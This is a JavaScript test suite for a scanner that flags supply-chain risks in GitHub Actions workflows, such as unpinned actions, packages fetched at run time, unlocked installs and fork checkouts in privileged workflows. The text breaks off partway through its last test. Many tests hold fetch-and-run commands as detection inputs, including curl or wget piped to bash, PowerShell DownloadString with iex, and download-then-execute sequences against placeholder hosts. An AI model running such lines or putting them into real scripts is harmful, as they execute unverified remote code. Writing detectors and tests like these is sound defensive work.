import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { keptSource, ownFilesOf, resolveAction, scanWorkflow, usesOfKey } from '../risk/index.js'
import { readUses, usesKey } from '../risk/actions/uses.js'
import { dockerfileFindings, latestOf, newestOfLines, tagVersion } from '../risk/actions/resolve.js'
import { scriptFinds } from '../risk/actions/scripts/commands.js'
import { lockedName, scriptFindings } from '../risk/actions/scripts/grade.js'
import { actionsSourceOf } from './_actions-source.js'

const SHA = char => char.repeat(40)
const ids = findings => findings.map(({ id, severity, line }) => `${id}/${severity}${line === undefined ? '' : `@${line}`}`)

describe('a uses: as GitHub reads it', () => {
  it('an action, a reusable workflow, the repository\'s own, an image, or none GitHub runs', () => {
    assert.deepEqual(readUses('actions/checkout@v4'), { kind: 'action', uses: 'actions/checkout@v4', repo: 'actions/checkout', path: '', ref: 'v4', pin: 'ref', comment: null })
    assert.deepEqual(readUses(`github/codeql-action/init@${SHA('a')}`, { comment: '# v3.28.0' }),
      { kind: 'action', uses: `github/codeql-action/init@${SHA('a')}`, repo: 'github/codeql-action', path: 'init', ref: SHA('a'), pin: 'sha', comment: 'v3.28.0' })
    assert.equal(readUses('org/repo/.github/workflows/ci.yml@main', { job: true }).kind, 'workflow')
    assert.equal(readUses('org/repo/sub@main', { job: true }).kind, 'invalid', 'a job uses a workflow file alone')
    assert.deepEqual(readUses('./.github/actions/setup/'), { kind: 'local', uses: './.github/actions/setup/', path: '.github/actions/setup' })
    assert.deepEqual(readUses('$/.github/actions/setup'), { kind: 'local', uses: '$/.github/actions/setup', path: '.github/actions/setup', self: true })
    assert.deepEqual(readUses('docker://alpine:3.20'), { kind: 'docker', uses: 'docker://alpine:3.20', image: 'alpine', tag: '3.20', digest: null })
    assert.equal(readUses(`docker://ghcr.io:443/o/i@sha256:${'b'.repeat(64)}`).digest, `sha256:${'b'.repeat(64)}`)
    for (const bad of ['actions/checkout', 'actions@v1', '-bad/x@v1', 'a/b/../c@v1', '${{ x }}@v1', 'docker://']) assert.equal(readUses(bad).kind, 'invalid', bad)
  })

  it('a pin: a full commit, a short one GitHub reads a branch or tag as too, or a ref', () => {
    assert.equal(readUses(`a/b@${SHA('c')}`).pin, 'sha')
    assert.equal(readUses('a/b@abc1234').pin, 'short-sha')
    assert.equal(readUses('a/b@v1.2.3').pin, 'ref')
    assert.equal(readUses('a/b@release/v1').ref, 'release/v1')
  })

  it('the version a comment beside a pin names, as Dependabot, Renovate, pinact and ratchet write one, else a branch or tag it names alone', () => {
    for (const [comment, version] of [['# v4.1.1', 'v4.1.1'], ['#v4', 'v4'], ['# tag=v4.1.1', 'v4.1.1'], ['# pin@v2', 'v2'], ['# ratchet:actions/checkout@v4', 'v4'],
      ['# 1.2.3', '1.2.3'], ['# needed for x', null], ['# v4 is fine', 'v4'], ['# v4x', 'v4x'], ['# main', 'main'], ['# release/v1', 'release/v1'],
      ['# ratchet:actions/checkout@main', 'main'], ['# v1/maintenance', 'v1/maintenance'], ['# ratchet:o/r@v1/maintenance', 'v1/maintenance'], ['# main branch', null], ['# a..b', null], ['# .x', null], ['# -x', null], ['# x/', null], ['# zizmor: ignore[x]', null]]) {
      assert.equal(readUses(`a/b@${SHA('d')}`, { comment }).comment, version, comment)
    }
  })

  it('is resolved once by its key, a commit\'s with its comment', () => {
    const uses = readUses(`Org/Repo/sub@${SHA('e')}`, { comment: '# v1.0.0' })
    assert.equal(usesKey(uses), `org/repo/sub@${SHA('e')} # v1.0.0`)
    assert.equal(usesKey(readUses('Org/Repo@v1', { comment: '# v1.0.0' })), 'org/repo@v1', 'a ref is resolved whatever its comment')
    assert.deepEqual(usesOfKey(usesKey(uses)), { ...readUses(`org/repo/sub@${SHA('e')}`, { comment: '# v1.0.0' }) })
    assert.equal(usesOfKey('org/repo/.github/workflows/x.yml@v1').kind, 'workflow')
    assert.equal(usesOfKey('not a key'), null)
    assert.equal(usesOfKey('org/repo@release#1').ref, 'release#1', 'a ref with a # in it')
    assert.deepEqual([usesOfKey('org/repo@main # checkout'), usesOfKey('org/repo@main # v1')], [{ ...readUses('org/repo@main'), checkout: true }, null],
      'a ref checkout looks for a branch first, as a key names it')
    assert.deepEqual([usesOfKey(`org/repo@${SHA('e')} # checkout`).checkout, usesOfKey(`org/repo@${SHA('e')} # checkout`).comment], [undefined, 'checkout'],
      'a commit\'s, whatever checks it out, its comment a branch so named')
  })
})

describe('what a script runs past a pin', () => {
  const finds = script => scriptFinds(script).map(({ kind, tool, name, spec, exact, line }) => [kind, tool ?? null, name ?? null, spec ?? null, exact ?? null, line])

  it('npm\'s tools: npx and its kin, by the package they run', () => {
    assert.deepEqual(finds('npx eslint .\nnpx --yes tool@1.2.3 --flag\nnpx -p @scope/pkg@latest cmd\nnpx --no-install tsc\nnpx -c "echo"\nnpm exec -- vitest@3.0.0\nbunx cowsay\nbun x cowsay@1.0.0'), [
      ['package', 'npx', 'eslint', null, false, 0], ['package', 'npx', 'tool', '1.2.3', true, 1], ['package', 'npx', '@scope/pkg', 'latest', false, 2],
      ['package', 'npm exec', 'vitest', '3.0.0', true, 5], ['package', 'bunx', 'cowsay', null, false, 6], ['package', 'bun x', 'cowsay', '1.0.0', true, 7],
    ])
    assert.deepEqual(finds('pnpm dlx create-next-app@14.0.0\npnpx degit x\nyarn dlx @yarnpkg/sdks\nnpm create vite@latest app\nnpm init -y\nyarn create @scope\nnpm i -g pnpm@9.1.0 typescript').map(([, tool, name, spec]) => [tool, name, spec]), [
      ['pnpm dlx', 'create-next-app', '14.0.0'], ['pnpx', 'degit', null], ['yarn dlx', '@yarnpkg/sdks', null], ['npm create', 'create-vite', 'latest'],
      ['yarn create', '@scope/create', null], ['npm i -g', 'pnpm', '9.1.0'], ['npm i -g', 'typescript', null],
    ])
  })

  it('an exec\'s own options, up to its command\'s name, the rest the command\'s', () => {
    const named = script => finds(script).map(([, tool, name]) => `${tool} ${name}`)
    assert.deepEqual(named('npx tsc -p tsconfig.json\nnpx tsc --noEmit -p .\nnpx left-pad -c config.js\nnpx left-pad --offline\nbunx left-pad --no\npnpm dlx left-pad --package x\nyarn dlx -q left-pad -c x\nnpm exec -- left-pad -c x'),
      ['npx tsc', 'npx tsc', 'npx left-pad', 'npx left-pad', 'bunx left-pad', 'pnpm dlx left-pad', 'yarn dlx left-pad', 'npm exec left-pad'])
    assert.deepEqual(named('npm exec left-pad -- -c\nnpm x left-pad -- --offline\nnpm exec left-pad -- --package=x\nnpm exec --yes left-pad -- --no\nnpm exec left-pad --offline -- x\nnpm exec left-pad --no -- -c\nnpx -- left-pad --offline\nnpm exec --'),
      ['npm exec left-pad', 'npm x left-pad', 'npm exec left-pad', 'npm exec left-pad', 'npx left-pad'])
    assert.deepEqual(named('npx --yes -p a -p b tsc -p x\nnpm exec --package=a -c "tsc -p x"\nnpm --offline exec left-pad\nnpx -y --offline left-pad\npnpm --package=a dlx b\nnpm exec --no -- left-pad'), ['npx a', 'npx b', 'npm exec a', 'pnpm dlx a'])
  })

  it('installs that resolve anew, and those that hold to the lockfile', () => {
    assert.deepEqual(finds('npm ci\nnpm install\npnpm install --frozen-lockfile\npnpm i --no-frozen-lockfile\nyarn\nyarn install --frozen-lockfile\nyarn build\nbun install\nnpm update').map(([kind, tool, , , , line]) => [kind, tool, line]), [
      ['unlocked-install', 'npm install', 1], ['unlocked-install', 'pnpm i --no-frozen-lockfile', 3], ['unlocked-install', 'yarn', 4], ['unlocked-install', 'bun install', 7], ['unlocked-install', 'npm update', 8],
    ])
    assert.deepEqual(finds('npm install --save-dev left-pad ./local file:../x'), [['package', 'npm install', 'left-pad', null, false, 0]])
    assert.deepEqual(finds('npm install -g $(npm pack | tail -1)\nnpx left-pad@$(cat .version)\nV=$(npm view left-pad version) npx left-pad@$V').map(([, tool, name, spec]) => [tool, name, spec]),
      [['npx', 'left-pad', '$(cat .version)'], ['npx', 'left-pad', '$V']], 'a substitution\'s words no packages')
    assert.deepEqual(finds('npm i -g dist/x-1.0.0.tgz /tmp/y.tar.gz\nyarn global add ./x\ngem install pkg/x-1.0.gem ./y.gem\nnpm i https://x.dev/z.tgz').map(([, tool, name]) => [tool, name]), [['npm i', 'https://x.dev/z.tgz']], 'a file it holds no package fetched')
  })

  it('a tool asked for its version or its help, or looked for, installs nothing', () => {
    assert.deepEqual(finds('yarn -v\nyarn --version && yarn --help\ncommand -v yarn\ncommand -V yarn || echo none\nnpm install --help\nbun install -h\nnpm -v'), [])
    assert.deepEqual(finds('command -p yarn\nyarn\ncommand npx left-pad\nyarn install --verbose').map(([kind, , , , , line]) => [kind, line]), [['unlocked-install', 0], ['unlocked-install', 1], ['package', 2], ['unlocked-install', 3]])
  })

  it('pnpm\'s -w, its workspace\'s root, takes no value, where npm\'s does and pnpm\'s -F', () => {
    assert.deepEqual(finds('pnpm add -w left-pad\npnpm -F web add is-odd\ncorepack pnpm@9.15.0 -w i is-even\nnpm install -w web is-ten\nnpm -w web install').map(([kind, tool, name]) => [kind, tool, name]),
      [['package', 'pnpm add', 'left-pad'], ['package', 'pnpm add', 'is-odd'], ['package', 'pnpm i', 'is-even'], ['package', 'npm install', 'is-ten'], ['unlocked-install', 'npm install', null]])
  })

  it('a script fetched and run: piped to a shell, substituted, or saved and then run', () => {
    for (const script of ['curl -fsSL https://x/i.sh | sudo -E bash -', 'wget -qO- https://x.sh | sh', 'bash <(curl -s https://codecov.io/bash)', '. <(curl -s https://x/env.sh)', 'set -e; . <(curl -s https://x/env.sh)',
      'sh -c "$(curl -fsSL https://x/install.sh)"', 'iex ((New-Object Net.WebClient).DownloadString("https://x/y.ps1"))', 'irm https://x | iex',
      'V="$(grep " #" f)"; bash <(curl -s https://x/i.sh)', 'curl -sSLo i.sh https://x/i.sh\nchmod +x i.sh\n./i.sh', 'wget -qO- https://x/a.sh > a.sh; bash a.sh', 'curl -O https://x/setup.sh && sh setup.sh']) {
      assert.ok(scriptFinds(script).some(({ kind }) => kind === 'remote-script'), script)
    }
    for (const script of ['curl -fsSL https://api.github.com/repos/x/y | jq .name', 'curl -o out.json https://x\ncat out.json', 'echo "curl x | sh"',
      '# bash <(curl -s https://codecov.io/bash)', 'make # iex (irm https://x)']) {
      assert.ok(!scriptFinds(script).some(({ kind }) => kind === 'remote-script'), script)
    }
  })

  it('a script an interpreter is fed, not data its own code or script reads', () => {
    const ran = script => scriptFinds(script).some(({ kind }) => kind === 'remote-script')
    for (const to of ['bash -s -- --version 1', 'bash -euo pipefail', 'sh -ex -', 'bash /dev/stdin --channel 8', 'python3 - --yes', 'python3 -u', 'node', 'node --input-type=module -', 'node --input-type module -', 'perl - App', 'php -- --install-dir=bin',
      'php -d memory_limit=-1', 'ruby', 'pwsh -NoProfile -ExecutionPolicy Bypass -Command -', 'iex', 'iex -ErrorAction Stop', 'Invoke-Expression -Verbose -ea 0 -OutVariable out']) assert.ok(ran(`curl -fsSL https://x/i | ${to}`), to)
    for (const to of ['python3 -c "import sys, json; print(json.load(sys.stdin))"', 'python -m json.tool', 'python -mjson.tool - x.json', 'python3 -Ic "x"', 'node -pe "JSON.parse(fs.readFileSync(0)).x"', 'node --eval "x"', 'node scripts/parse.js', 'perl -ne "print"', 'ruby -rjson -e "x"',
      'php -r "x"', 'bash -c "cat > x.json"', 'bash scripts/unpack.sh', 'pwsh -Command "$input"']) assert.ok(!ran(`V=$(curl -fsSL https://x/i.json | ${to})`), to)
  })

  it('a file saved and then run as an interpreter\'s script, not one its script takes', () => {
    const ran = script => scriptFinds(script).some(({ kind }) => kind === 'remote-script')
    for (const run of ['python3 -u i', 'bash -euo pipefail ./i --yes', 'node --require ./hook i', 'node --env-file .env i', 'pwsh -ExecutionPolicy Bypass -File i', 'source i', '. ./i', 'sudo sh i', 'bash -- i', 'bash -e - i --yes', 'bash -euoE pipefail i']) assert.ok(ran(`curl -fsSL -o i https://x/i\n${run}`), run)
    for (const run of ['python scripts/parse.py i', 'bash scripts/unpack.sh i', 'node -e "x" i', 'python3 -m json.tool i', 'python3 - i', 'bash -s i', 'source env.sh i', 'cat i']) assert.ok(!ran(`curl -fsSL -o i https://x/i\n${run}`), run)
    assert.ok(!ran('curl -o - https://x/i.json\nmake | bash -s'), 'nor one written to the output')
    for (const run of ['python -m pdb -c c i.py', 'python3 -um cProfile -o out ./i.py --yes', 'python -mpytest tests i.py']) assert.ok(ran(`curl -fsSL -o i.py https://x/i\n${run}`), run)
    for (const run of ['python -c "x" i.py', 'python -m http.server', 'python b.py -m i.py']) assert.ok(!ran(`curl -fsSL -o i.py https://x/i\n${run}`), run)
  })

  it('a file saved and then loaded by an interpreter\'s option, or run past one\'s value, not one it only reads', () => {
    const ran = run => scriptFinds(`curl -fsSL -o i.x https://x/i\n${run}`).some(({ kind }) => kind === 'remote-script')
    for (const run of ['node -r ./i.x b.js', 'node --require=./i.x b.js', 'node --import ./i.x b.js', 'node --experimental-loader ./i.x b.js', 'node -r tsx/cjs -r ./i.x b.ts', 'node -e "x" -r ./i.x', 'node --eval=x --title y -r ./i.x', 'node --test --test-reporter ./i.x b.js',
      'ruby -r ./i.x -e 1', 'ruby -wr./i.x b.rb', 'ruby -e1 -r ./i.x', 'ruby -e 1 -e 2 -r ./i.x', 'php -d auto_prepend_file=./i.x b.php', 'php -z ./i.x b.php', 'bash --rcfile i.x', 'bash --init-file ./i.x -ic x']) assert.ok(ran(run), run)
    for (const run of ['node --title b i.x', 'node --test-reporter spec i.x', 'node --cpu-prof --cpu-prof-dir ./p i.x', 'node --test b.js i.x', 'ruby -E utf-8 i.x', 'ruby --disable gems i.x', 'php -S localhost:80 -t public i.x', 'php --define a=1 i.x',
      'bash -oe pipefail i.x', 'python3 -uX dev i.x', 'perl -wI lib i.x', 'pwsh -SettingsFile s.json i.x', 'iex -ErrorAction Stop ./i.x', 'iex (Get-Content -Raw ./i.x)', 'iex (Get-Content i.x | Out-String)']) assert.ok(ran(run), run)
    for (const run of ['node --env-file i.x b.js', 'node --experimental-strip-types b.ts i.x', 'node -r ./b.js b.js i.x', 'node b.js --test i.x', 'node -e "x" --title i.x', 'node --run build i.x', 'ruby -rjson -e "x" i.x', 'php -c i.x b.php', 'php -d openssl.cafile=i.x b.php',
      'bash --rcfile b.sh -c "x" i.x', 'bash -euo pipefail b.sh i.x', 'pwsh -File b.ps1 -In i.x', 'iex "npm ci"']) assert.ok(!ran(run), run)
  })

  it('other ecosystems\' tools, images and clones', () => {
    assert.deepEqual(finds('pip install --upgrade pip\npip install requests==2.31.0 flask\npython -m pip install -r requirements.txt\npip install git+https://github.com/x/y\nuvx ruff\npipx run --spec black==24.1.0 black .').map(([, tool, name, spec, exact]) => [tool, name, spec, exact]), [
      ['pip', 'pip', null, false], ['pip', 'requests', '==2.31.0', true], ['pip', 'flask', null, false], ['pip', 'git+https://github.com/x/y', null, false], ['uvx', 'ruff', null, false], ['pipx run', 'black', '==24.1.0', true],
    ])
    assert.deepEqual(finds('go install golang.org/x/tools/cmd/goimports@latest\ngo install github.com/x/y@v1.2.3\ncargo install cargo-audit\ncargo install --locked cargo-deny@0.14.0\ngem install bundler -v 2.4.22\ndeno run npm:cowsay@1.5.0').map(([, tool, name, spec, exact]) => [tool, name, spec, exact]), [
      ['go install', 'golang.org/x/tools/cmd/goimports', 'latest', false], ['go install', 'github.com/x/y', 'v1.2.3', true], ['cargo install', 'cargo-audit', null, false],
      ['cargo install', 'cargo-deny', '0.14.0', true], ['gem install', 'bundler', '2.4.22', true], ['deno run', 'cowsay', '1.5.0', true],
    ])
    assert.deepEqual(scriptFinds('docker run --rm -v $PWD:/w -w /w node:20 npm test\ngit clone https://github.com/x/y.git && make').map(({ kind, text, url }) => [kind, text ?? url]),
      [['image', 'node:20'], ['clone', 'https://github.com/x/y.git']])
  })

  it('a version as uv and gem write one beside a name, exact or not', () => {
    assert.deepEqual(finds('uvx ruff@0.5.0 check\nuv tool install ruff[x]@0.5.0\nuvx ruff@latest\nuvx ruff@${{ env.RUFF }}\nuvx --from ruff==0.5.0 ruff\ngem install bundler:2.4.22 rake\ngem install rake:">= 13"\ngem install rails -v 7.1.0').map(([, tool, name, spec, exact]) => [tool, name, spec, exact]), [
      ['uvx', 'ruff', '0.5.0', true], ['uv tool install', 'ruff', '0.5.0', true], ['uvx', 'ruff', 'latest', false], ['uvx', 'ruff', '$EXPRESSION', false], ['uvx', 'ruff', '==0.5.0', true],
      ['gem install', 'bundler', '2.4.22', true], ['gem install', 'rake', null, false], ['gem install', 'rake', '>= 13', false], ['gem install', 'rails', '7.1.0', true],
    ])
  })

  it('the image docker runs, past every option and its value', () => {
    const image = script => scriptFinds(script).map(({ text }) => text)
    for (const run of ['docker run -dp 5432:5432', 'docker run --net host', 'docker run --cap-drop ALL --security-opt x', 'docker run -itv $PWD:/w -w /w', 'docker run -itp8080:80 -eA=1', 'docker run -d --health-cmd "x y" --init --rm --privileged --read-only -P',
      'docker run --memory-swap 1g --ip6 ::1 --gpus=all -a stdin -h host -it', 'docker create --quiet --log-opt max-size=1m', 'docker pull -a', 'docker pull -q --platform linux/arm64', 'podman run --replace --userns keep-id', 'docker run --use-api-socket',
      'docker run -e SHA=$(git rev-parse HEAD) --name "x-$(date "+%s %N")" -v $(pwd):/w', 'docker run --']) {
      assert.deepEqual(image(`${run} node:20 npm test`), ['node:20'], run)
    }
  })

  it('Python\'s tools given a path, the project\'s own or a file\'s, fetch nothing by it', () => {
    assert.deepEqual(finds('pip install .[dev]\npip install ".[test]" -e ..\npip install dist/foo-1.0-py3-none-any.whl foo-1.0.tar.gz /tmp/x.whl[a]\npipx install .\nuv tool install ./tool\nuvx --from . cmd\npip install file:dist/x.whl file:///tmp/y.whl "z @ file:///tmp/z.whl"'), [])
    assert.deepEqual(finds('pip install .[dev] flask[async]\npip install "x @ git+https://github.com/x/y"\npip install https://x.dev/dist/x.whl git+ssh://git@github.com/x/y').map(([, tool, name]) => [tool, name]),
      [['pip', 'flask'], ['pip', 'x'], ['pip', 'https://x.dev/dist/x.whl'], ['pip', 'git+ssh://git@github.com/x/y']])
  })

  it('past settings, wrappers and comments, and in what a substitution runs', () => {
    assert.deepEqual(finds('FOO=1 sudo -u ci env A=b npx cowsay \\\n  --arg\n# npx commented\necho done # npx neither\nV=$(npx -y semver@7.5.0 -i patch 1.0.0)').map(([, tool, name, , , line]) => [tool, name, line]),
      [['npx', 'cowsay', 0], ['npx', 'semver', 4]])
  })
})

describe('a script\'s findings, graded', () => {
  const run = script => ({ script, line: 10, start: 11 })
  const graded = (script, context = {}) => ids(scriptFindings(run(script), { locked: () => false, installed: () => false, external: false, triggers: [], ...context }))

  it('npx runs the project\'s own where a lockfile locks it and it was installed, before or earlier in the script', () => {
    const locked = name => lockedName(new Set(['eslint', 'typescript']), name)
    assert.deepEqual(graded('npx eslint .', { locked }), ['fetched-package/high@11'], 'before any install')
    assert.deepEqual(graded('npx eslint .', { locked, installed: () => true }), [])
    assert.deepEqual(graded('npm ci\nnpx eslint .\nnpx tsc', { locked }), [], 'an install earlier in the script, tsc by typescript\'s')
    assert.deepEqual(graded('npm ci && npx eslint .', { locked }), [], 'an install earlier on its line')
    assert.deepEqual(graded('npx eslint . && npm ci', { locked }).length, 1, 'and one after it')
    assert.deepEqual(graded('npm ci --prefix web && npm ci && npx eslint .', { locked }), [], 'any install before it, not the first alone')
    assert.deepEqual(graded('bash -c \'npx eslint .\' && npm ci', { locked }).length, 1, 'a shell\'s command line where the shell runs')
    assert.deepEqual(graded('echo "$(npx eslint --version)" && npm ci', { locked }).length, 1, 'a command substitution before its command')
    assert.deepEqual(graded('npm ci && echo "$(npx eslint --version)"', { locked }), [], 'and after an install before it')
    assert.deepEqual([graded('npm ci --prefix . && npx eslint .', { locked }), graded('pnpm -C ./ install && npx eslint .', { locked })], [[], []], 'an install naming its own directory')
    const dev = () => 'dev'
    assert.deepEqual([graded('npm ci --omit=dev && npx eslint .', { locked: dev }).length, graded('npm ci --omit=dev && npx eslint .', { locked }).length], [1, 0],
      'one leaving devDependencies out, for one only they need')
    assert.deepEqual(graded('npx eslint .', { locked: dev, installed: only => !only }).length, 1, 'and in a step before')
    assert.deepEqual([graded('NODE_ENV=production npm ci && npx eslint .', { locked: dev }).length, graded('export NODE_ENV=production\nnpm ci\nnpx eslint .', { locked: dev }).length,
      graded('NODE_ENV=production npm ci --include=dev && npx eslint .', { locked: dev }).length], [1, 1, 0], 'NODE_ENV production, of the command or exported')
    assert.deepEqual([graded('NODE_ENV=production npm ci --include dev && npx eslint .', { locked: dev }), graded('npm ci --omit=dev --include=dev && npx eslint .', { locked: dev })], [[], []],
      'devDependencies included, whatever leaves them out')
    assert.deepEqual(graded('npm ci --prefix web\nnpx eslint .', { locked }).length, 1, 'an install earlier in the script, of another directory')
    assert.deepEqual([graded('npm ci --dry-run && npx eslint .', { locked }).length, graded('npm ci --dry-run=true && npx eslint .', { locked }).length], [1, 1], 'one that installs nothing')
    assert.deepEqual(graded('pnpm -w install\nnpx eslint .', { locked }), [], 'an install of a workspace\'s root')
    for (const asked of ['yarn -v', 'yarn --version', 'command -v yarn', 'npm install --help']) assert.deepEqual(graded(`${asked}\nnpx eslint .`, { locked: () => true }), ['fetched-package/high@12'], asked)
    assert.deepEqual(graded('bash -euc "npx left-pad"\n/bin/sh -c \'curl -fsSL https://x/i.sh | sh\'\nash -c "npx is-odd"'), ['fetched-package/high@11', 'remote-script/high@12', 'fetched-package/high@13'], 'a shell\'s command line')
    assert.deepEqual(graded('pwsh -NoProfile -ExecutionPolicy Bypass -Command \'iwr https://x/s -OutFile s.ps1; ./s.ps1\'\npowershell -noninteractive -c \'iwr https://x/t -OutFile t.ps1; ./t.ps1\'\nPowerShell.exe -Command \'iwr https://x/u -OutFile u.ps1; ./u.ps1\''),
      ['remote-script/high@11', 'remote-script/high@12', 'remote-script/high@13'], 'PowerShell\'s, by -Command in any case, its .exe too')
    assert.deepEqual(graded('/usr/bin/env bash -c "npx left-pad"\ncorepack pnpm dlx is-odd\ncorepack pnpm@9.15.0 dlx is-even\ncurl -fsSL https://x/i.sh | env -S bash'), ['fetched-package/high@11', 'fetched-package/high@12', 'fetched-package/high@13', 'remote-script/high@14'],
      'past a wrapper by its path, and Corepack, a version of the manager too')
    assert.deepEqual(graded('curl -fsSL https://x/i.sh | tr -d "\\r" | bash\ncurl -fsSL https://x/a.txt | tr -d "\\r" > a.txt'), ['remote-script/high@11'], 'piped through another to a shell')
    assert.deepEqual(graded('npx left-pad', { locked, installed: () => true }), ['fetched-package/high@11'], 'locked by none')
    assert.deepEqual(graded('npx left-pad@1.3.0', { installed: () => true }), ['fetched-package/moderate@11'], 'a version, not its integrity')
    const versions = name => lockedName(new Set(['eslint', 'eslint@8.57.0']), name)
    assert.deepEqual(graded('npm ci\nnpx eslint@8.57.0 .\nnpx eslint@v9.0.0 .', { locked: versions }), ['fetched-package/moderate@13'], 'a version, the project\'s own where a lockfile locks that one')
    assert.deepEqual(graded('npm i -g corepack@${V}'), ['fetched-package/moderate@11'], 'a version a variable names')
    assert.deepEqual(graded('npx eslint', { external: true, installed: () => true }), [], 'another\'s action, in a workspace that installed')
    assert.deepEqual(graded('pnpm install --frozen-lockfile ${{ inputs.ignore-scripts == \'true\' && \'--ignore-scripts\' || \'\' }}\nnpx eslint .', { locked }), [],
      'an install an expression adds to, as a variable would')
    assert.deepEqual(graded('pnpm install ${{ inputs.flags &&\n  \'--ignore-scripts\' || \'\' }}\nnpx eslint .\ncurl -fsSL https://x/i.sh | sh', { locked }), ['remote-script/high@14'], 'one over lines, its lines kept')
    assert.deepEqual(graded('echo ${{ format(\'{{0}}\', github.sha) }}; curl -fsSL https://x/i.sh | sh'), ['remote-script/high@11'], 'one with braces in its strings')
  })

  it('an install in a step before counts where node finds what it installed: its directory or one below', () => {
    const lockfiles = [{ path: 'api/package-lock.json', names: new Set(['eslint']) }, { path: 'package-lock.json', names: new Set(['eslint']) }]
    const job = (install, runs, command = 'npm ci') => `on: push\njobs:\n  a:\n    steps:\n      - run: ${command}\n        working-directory: ${install}\n      - run: npx eslint .\n        working-directory: ${runs}\n`
    assert.deepEqual(ids(scanWorkflow('workflow', job('web', 'api'), { lockfiles }).findings), ['fetched-package/high@7'], 'web installed, api not')
    assert.deepEqual(ids(scanWorkflow('workflow', job('.', 'api'), { lockfiles }).findings), [], 'installed above it')
    assert.deepEqual(ids(scanWorkflow('workflow', job('api', 'api'), { lockfiles }).findings), [])
    const nested = [{ path: 'api/package-lock.json', names: new Set() }, { path: 'package-lock.json', names: new Set(['eslint']) }]
    assert.deepEqual(ids(scanWorkflow('workflow', job('api', 'api'), { lockfiles: nested }).findings), ['fetched-package/high@7'], 'locked above, by another project\'s lockfile than its own')
    const script = (lines, locks) => ids(scanWorkflow('workflow', `on: push\njobs:\n  a:\n    steps:\n      - run: |\n${lines.map(line => `          ${line}\n`).join('')}`, { lockfiles: locks }).findings)
    const own = [{ path: 'api/package-lock.json', names: new Set(['eslint']) }]
    assert.deepEqual([script(['cd api && npm ci && npx eslint .'], own), script(['cd api && npm ci && npx eslint .'], nested), script(['cd ./api', 'npm ci', 'cd ..', 'npx eslint .'], own)],
      [[], ['fetched-package/high@6'], ['fetched-package/high@9']], 'where a script\'s cd moves to, and back')
    assert.deepEqual(script(['ROOT=$(cd api && pwd)', 'bash -c "cd api"', 'npm ci', 'npx eslint .'], own), ['fetched-package/high@9'], 'not where a substitution\'s or a shell\'s cd moves to')
    assert.deepEqual([ids(scanWorkflow('workflow', job('.', 'api', 'cd api && npm ci'), { lockfiles }).findings), ids(scanWorkflow('workflow', job('.', 'web', 'cd api && npm ci'), { lockfiles }).findings)],
      [[], ['fetched-package/high@7']], 'and an install there, in a step before')
    assert.deepEqual(ids(scanWorkflow('workflow', job('.', 'api', 'npm ci --prefix web'), { lockfiles }).findings), ['fetched-package/high@7'], 'the directory an install names')
    assert.deepEqual(ids(scanWorkflow('workflow', job('web', 'api', 'pnpm -C ../api install'), { lockfiles }).findings), [])
    assert.deepEqual(ids(scanWorkflow('workflow', job('.', 'api', 'npm --prefix=api ci'), { lockfiles }).findings), [], 'its option before its command')
    assert.deepEqual(ids(scanWorkflow('workflow', job('.', 'api', 'npm ci --prefix web && npm ci --prefix api'), { lockfiles }).findings), [], 'each install of a script')
    const devLocked = [{ path: 'package-lock.json', names: new Set(['eslint', 'typescript']), dev: new Set(['typescript']) }]
    assert.deepEqual(ids(scanWorkflow('workflow', job('.', '.', 'npm ci --omit dev'), { lockfiles: devLocked }).findings), [], 'a package more than devDependencies need')
    assert.deepEqual(ids(scanWorkflow('workflow', job('.', '.', 'npm ci --omit dev').replace('npx eslint', 'npx tsc'), { lockfiles: devLocked }).findings), ['fetched-package/high@7'], 'one only they need, by its program')
    const production = job('.', '.', 'npm ci').replace('npx eslint', 'npx tsc').replace('jobs:', 'env:\n  NODE_ENV: production\njobs:')
    assert.deepEqual(ids(scanWorkflow('workflow', production, { lockfiles: devLocked }).findings), ['fetched-package/high@9'], 'the workflow\'s env setting NODE_ENV to production')
    assert.deepEqual(ids(scanWorkflow('workflow', job('api', 'api', 'npm i -g pnpm'), { lockfiles }).findings), ['fetched-package/high@5', 'fetched-package/high@7'], 'a global install, itself fetched')
    assert.deepEqual(ids(scanWorkflow('workflow', job('api', 'api', 'npm install --package-lock-only'), { lockfiles }).findings), ['unlocked-install/moderate@5', 'fetched-package/high@7'], 'one writing the lockfile alone')
    assert.deepEqual(ids(scanWorkflow('workflow', job('${{ matrix.project }}', 'api'), { lockfiles }).findings), ['fetched-package/high@7'], 'one an expression names, for another')
    assert.deepEqual(ids(scanWorkflow('workflow', job('${{ matrix.project }}', '${{ matrix.project }}'), { lockfiles }).findings), [], 'and for the same')
    assert.deepEqual(ids(scanWorkflow('workflow', job('${{ matrix.project }}', '${{ matrix.project }}'), { lockfiles: lockfiles.slice(0, 1) }).findings), ['fetched-package/high@7'], 'its lockfiles those above any directory')
  })

  it('an action of the repository\'s own counts as an install where it installs', () => {
    const lockfiles = [{ path: 'package-lock.json', names: new Set(['eslint']) }]
    const workflow = 'on: push\njobs:\n  a:\n    steps:\n      - uses: ./.github/actions/setup\n      - run: npx eslint .\n'
    const scan = actions => ids(scanWorkflow('workflow', workflow, { lockfiles, actions: actions && new Map(Object.entries(actions)) }).findings)
    const action = script => `runs:\n  using: composite\n  steps:\n    - run: ${script}\n      shell: bash\n`
    assert.deepEqual(scan({ '.github/actions/setup': action('npm ci') }), [])
    assert.deepEqual([scan({}), scan({ '.github/actions/setup': action('npm run lint') }), scan({ '.github/actions/setup': 'runs: [' })], [['fetched-package/high@6'], ['fetched-package/high@6'], ['fetched-package/high@6']],
      'none, one that doesn\'t, one GitHub can\'t run')
    assert.deepEqual(scan({ '.github/actions/setup': action('npm ci --prefix web') }), ['fetched-package/high@6'], 'one that installs another directory\'s')
    assert.deepEqual(scan(undefined), [], 'none told')
    const wrapper = 'runs:\n  using: composite\n  steps:\n    - uses: ./lint\n'
    assert.deepEqual([scan({ '.github/actions/setup': wrapper, lint: action('npm ci') }), scan({ '.github/actions/setup': wrapper, lint: wrapper.replace('./lint', './.github/actions/setup') })],
      [[], ['fetched-package/high@6']], 'one using an action of its own, by that one, however they use each other')
  })

  it('a privileged workflow checking out a fork\'s repository, at its default branch', () => {
    const job = (on, repository) => `on: ${on}\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@${SHA('c')}\n        with:\n          repository: \${{ ${repository} }}\n`
    assert.deepEqual(ids(scanWorkflow('workflow', job('pull_request_target', 'github.event.pull_request.head.repo.full_name')).findings), ['pwn-request/critical@7'])
    assert.deepEqual(ids(scanWorkflow('workflow', job('workflow_run', 'github.event.workflow_run.head_repository.full_name')).findings), ['pwn-request/critical@7'])
